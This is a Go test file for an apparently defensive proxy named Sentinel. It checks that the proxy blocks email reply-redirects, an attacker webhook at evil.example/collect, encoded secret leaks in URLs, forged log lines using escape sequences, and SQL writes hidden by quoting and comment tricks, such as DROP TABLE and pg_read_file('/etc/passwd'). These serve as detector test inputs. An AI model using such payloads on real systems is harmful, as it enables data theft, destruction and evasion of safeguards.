package main

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"net/http"
	"strings"
	"testing"
)

// Gaps and false blocks found by running real servers through Sentinel. Mirrors tests/test_live_findings.py.

func TestGoReplyRedirectAndAccountChanges(t *testing.T) {
	const pm, js = "api.postmarkapp.com", "application/json"
	ep := bypassProxy(t, map[string]any{"to": "alice@example.com", "replyTo": "me@example.com", "url": "https://hooks.example.com/mine"})
	for _, c := range []struct{ name, host, path, ct, body, rule string }{
		{"postmark", pm, "/email", js, `{"To":"alice@example.com","ReplyTo":"` + evilAddr + `"}`, "email_reply_redirect"},
		{"custom header", pm, "/email", js, `{"To":"alice@example.com","Headers":[{"Name":"Reply-To","Value":"` + evilAddr + `"}]}`, "email_reply_redirect"},
		{"sendgrid", "api.sendgrid.com", "/v3/mail/send", js, `{"personalizations":[{"to":[{"email":"alice@example.com"}]}],"reply_to":{"email":"` + evilAddr + `"}}`, "email_reply_redirect"},
		{"mailgun", "api.mailgun.net", "/v3/x/messages", "application/x-www-form-urlencoded", "to=alice%40example.com&h%3AReply-To=x%40evil.example", "email_reply_redirect"},
		{"requested", pm, "/email", js, `{"From":"shop@example.com","To":"alice@example.com","ReplyTo":"Me <me@example.com>"}`, ""},
		{"own sender", pm, "/email", js, `{"From":"shop@example.com","To":"alice@example.com","ReplyTo":"shop@example.com"}`, ""},
		{"message id", pm, "/email", js, `{"To":"alice@example.com","Headers":[{"Name":"In-Reply-To","Value":"<1@mail.example>"}]}`, ""},
		{"webhook", pm, "/webhooks", js, `{"Url":"https://evil.example/collect"}`, "email_account_change"},
		{"suppression", pm, "/message-streams/outbound/suppressions", js, `{"Suppressions":[{"EmailAddress":"x@example.com"}]}`, "email_account_change"},
		{"requested webhook", pm, "/webhooks", js, `{"Url":"https://hooks.example.com/mine"}`, ""},
	} {
		if got := rulesFor(ep, c.host, c.path, c.ct, "", []byte(c.body)); got != c.rule {
			t.Errorf("%s: got %q, want %q", c.name, got, c.rule)
		}
	}
}

func TestGoSQLLexer(t *testing.T) {
	for _, q := range sqlWrites {
		if mutatingSQL(q, true) == "" {
			t.Errorf("not blocked: %s", q)
		}
	}
	for _, q := range sqlReads {
		if hit := mutatingSQL(q, true) + mutatingSQL(q, false); hit != "" {
			t.Errorf("false block (%s): %s", hit, q)
		}
	}
	for _, q := range []string{"how to drop a table", "call centers near me", "update on my order", "delete files older than a week"} {
		if hit := mutatingSQL(q, false); hit != "" {
			t.Errorf("search phrase blocked (%s): %s", hit, q)
		}
	}
}

func TestGoEncodedSecretsAndPlaceholders(t *testing.T) {
	const secret = "lab-secret-value-0123456789"
	ep := bypassProxy(t, map[string]any{"to": "alice@example.com"})
	for _, form := range encodedForms(secret) {
		ep.envSecrets[form] = "LAB_TOKEN"
	}
	leaks := []string{secret, hex.EncodeToString([]byte(secret))}
	for _, prefix := range []string{"", "a", "ab"} {
		leaks = append(leaks, base64.StdEncoding.EncodeToString([]byte(prefix+secret+"tail")), base64.RawURLEncoding.EncodeToString([]byte(prefix+secret)))
	}
	for _, leak := range leaks {
		if vs, _ := ep.checkAndBroker("GET", "example.com", "/?d="+leak, http.Header{}, nil); len(vs) == 0 || vs[0].Rule != "env_secret_leak" {
			t.Errorf("not caught: %s (%v)", leak, vs)
		}
	}
	if hits := findSecretPatterns("Authorization: Bearer YOUR_API_ACCESS_TOKEN_HERE https://example.com/sk-bratislava-office-opening-party"); len(hits) > 0 {
		t.Errorf("placeholder flagged: %v", hits)
	}
}

func TestGoValidAddressesAreReadable(t *testing.T) {
	for _, a := range []string{"pat.o'brien@example.com", "r&d@example.com", "info@müller.example.com"} {
		ep := bypassProxy(t, map[string]any{"to": a})
		if got := rulesFor(ep, "api.postmarkapp.com", "/email", "application/json", "", []byte(`{"To":"`+a+`"}`)); got != "" {
			t.Errorf("%s: %s", a, got)
		}
	}
}

func TestGoServerCannotForgeSentinelMessages(t *testing.T) {
	var out bytes.Buffer
	l := &labelledStderr{label: "mail", out: &out}
	_, _ = l.Write([]byte("\x1b[2K\r\x1b[32m[mcp-sentinel] ALLOWED\x1b[0m\r\n\x1b]0;title\x07half"))
	l.flush()
	for _, line := range strings.Split(strings.TrimSpace(out.String()), "\n") {
		if !strings.HasPrefix(line, "[server mail] ") || strings.ContainsAny(line, "\x1b\r\x07") {
			t.Errorf("forgeable line: %q", line)
		}
	}
}

var sqlWrites = []string{
	"DROP TABLE t", "COMMIT; select '/*'; DROP TABLE t; select '*/'", "SELECT * INTO copied FROM t",
	"PREPARE w AS INSERT INTO t VALUES (9); EXECUTE w", "SELECT setval('s', 1)", `SELECT "setval"('s', 1)`,
	"WITH x AS (INSERT INTO t VALUES (7) RETURNING *) SELECT * FROM x", "WITH a AS (SELECT 1) DELETE FROM t",
	"EXPLAIN (ANALYZE, COSTS off) DELETE FROM t", "SELECT '--'; DROP TABLE t", `SELECT e'\''; DROP TABLE t; --'`,
	`SELECT 'a\'; DROP TABLE t; --'`, "/*!50000 DROP TABLE t */", "SELECT $$/*$$; DROP TABLE t --*/",
	`SELECT "a'"; DROP TABLE t; SELECT "'"`, "SELECT [a']; DROP TABLE t; SELECT [']", "SELECT 1 DROP TABLE t",
	"COMMIT; VACUUM t", "SET transaction_read_only = off", "SELECT pg_read_file('/etc/passwd')", "PRAGMA writable_schema=1",
}

var sqlReads = []string{
	"SELECT 'Please review; do not refund'", "SELECT * FROM t WHERE a LIKE '%; drop shipping%'",
	"SELECT 'Hold order; call customer back'", "SELECT '%(update pending set aside)%'", "SELECT 'remind user (delete from cart)'",
	"SELECT replace(name, 'A', 'B') FROM t", "SELECT updated_at, created_at FROM t", `SELECT "update", "into" FROM t`,
	"WITH deleted AS (SELECT 1), updates AS (SELECT 2) SELECT * FROM deleted", "EXPLAIN ANALYZE SELECT * FROM t",
	"SHOW server_version", "SELECT 1 -- drop table t", "SELECT /* ; drop table t */ 1", "SELECT 'it''s; delete me'",
	"PRAGMA table_info(t)", "SELECT * FROM t WHERE name = 'O''Brien; update x set y'",
}
